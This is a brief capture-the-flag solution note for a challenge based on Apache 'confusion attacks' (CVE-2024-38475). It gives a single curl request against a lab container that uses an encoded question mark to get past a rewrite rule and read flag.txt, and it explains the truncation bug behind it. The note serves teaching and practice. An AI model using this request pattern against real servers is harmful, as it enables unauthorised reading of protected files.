This challenges revolves around the bugs in this blog post: https://blog.orange.tw/posts/2024-08-confusion-attacks-en/
The Apache and oranges hint towards it.
Solution:
```
curl http://172.17.0.2/flag.txt%3flol.png
```
CVE-2024-38475
This is a truncation bug where the .png is used to trigger the rewrite rule but when the file path is accessed everything after the `?` is removed, thus accessing a file it shouldn't